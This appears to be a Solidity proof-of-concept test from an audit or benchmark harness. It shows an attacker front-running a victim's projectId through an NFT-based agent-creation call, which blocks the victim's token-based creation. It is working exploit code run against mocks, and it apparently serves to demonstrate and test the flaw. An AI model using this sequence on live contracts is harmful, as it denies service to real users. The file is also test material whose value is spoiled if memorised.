// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_295_L01_r3 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);
    string constant PROPOSAL = "proposal";
    string constant URL = "http://x";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        _setup(nft);

        bytes32 p1 = keccak256("p1");
        bytes32 p2 = keccak256("p2");

        // Legitimate operation before the attack must succeed.
        vm.prank(VICTIM);
        bool okBefore = _probe("victimCreateAgent", address(blueprint), _createAgentTokenCalldata(p1));
        assertTrue(okBefore, "legit op before should succeed");

        // Attacker front-runs with an NFT-based agent creation on the victim's projectId.
        vm.prank(ATTACKER);
        blueprint.createAgentWithNFT(p2, PROPOSAL, address(0), URL, 1);

        // Attacker now owns the projectId (claimed via a different creation path).
        assertEq(blueprint.getLatestUserProjectID(ATTACKER), p2, "attacker did not claim projectId");

        // Fresh legitimate operation of the same kind now reverts -> DoS.
        vm.prank(VICTIM);
        bool okAfter = _probe("victimCreateAgent", address(blueprint), _createAgentTokenCalldata(p2));
        assertFalse(okAfter, "victim op after attack should revert");
    }

    function _setup(MockERC721 nft) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setNFTContractAddress(address(nft));

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        nft.mint(ATTACKER, 1);
    }

    function _createAgentTokenCalldata(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid, PROPOSAL, address(0), URL, address(mockToken)
        );
    }
}

